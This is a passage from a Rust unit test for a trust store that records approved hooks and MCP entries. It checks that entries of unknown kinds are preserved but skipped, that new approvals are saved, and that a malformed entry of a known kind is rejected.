        let newer = r#"{"kind":"a_kind_of_the_future","path":"p","more":[1]}"#;
        let hook = r#"{"kind":"hook","path":"h","sha256":"s","confirmed_at_ms":1,"label":null}"#;
        let store = format!(r#"{{"version":1,"entries":[{newer},{hook}]}}"#);
        fs::write(trust_path(dir.path()), store).expect("write store");
        let entries = load_trust_entries(dir.path()).expect("load");
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].kind, TrustKind::Hook);

        approve_trust(dir.path(), TrustKind::Mcp, None, "m", b"x", None, 2).expect("approve");
        assert_eq!(load_trust_entries(dir.path()).expect("load").len(), 2);
        let raw = fs::read(trust_path(dir.path())).expect("read store");
        let doc: serde_json::Value = serde_json::from_slice(&raw).expect("json");
        let kept: serde_json::Value = serde_json::from_str(newer).expect("json");
        let entries = doc["entries"].as_array().expect("entries");
        assert!(entries.contains(&kept), "{entries:?}");

        let broken = r#"{"version":1,"entries":[{"kind":"hook"}]}"#;
        fs::write(trust_path(dir.path()), broken).expect("write store");
        assert!(load_trust_entries(dir.path()).is_err(), "a known kind");
    }
}
